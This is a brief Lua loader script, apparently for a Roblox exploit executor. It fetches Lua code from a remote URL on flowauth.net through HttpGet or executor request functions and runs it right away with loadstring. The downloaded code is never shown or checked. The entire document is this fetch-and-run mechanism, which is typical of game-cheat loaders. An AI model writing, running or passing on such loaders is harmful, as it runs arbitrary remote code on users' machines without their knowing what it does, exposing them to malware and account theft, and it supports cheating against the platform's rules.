local url = "https://flowauth.net/v1/loaders/366f7b277bc500a734165295db2898c6.lua"

local function getSource(targetUrl)
    local ok, body = pcall(function() return game:HttpGet(targetUrl) end)
    if ok and type(body) == "string" and body ~= "" then
        return body
    end
    
    local req = request or http_request or (syn and syn.request)
    if req then
        local reqOk, res = pcall(req, { Url = targetUrl, Method = "GET" })
        if reqOk and type(res) == "table" then
            return res.Body
        end
    end
    return nil
end

local source = getSource(url)
if source then
    local fn = loadstring(source)
    if fn then
        fn()
    end
end
